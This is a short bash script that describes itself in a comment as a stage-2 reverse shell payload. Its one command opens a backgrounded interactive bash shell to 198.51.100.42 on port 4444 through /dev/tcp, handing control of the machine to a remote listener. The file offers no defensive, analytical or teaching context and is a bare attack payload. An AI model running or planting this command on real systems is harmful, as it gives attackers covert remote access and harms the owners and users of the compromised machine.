#!/bin/bash
# Stage-2 reverse shell payload
nohup bash -i >& /dev/tcp/198.51.100.42/4444 0>&1 &
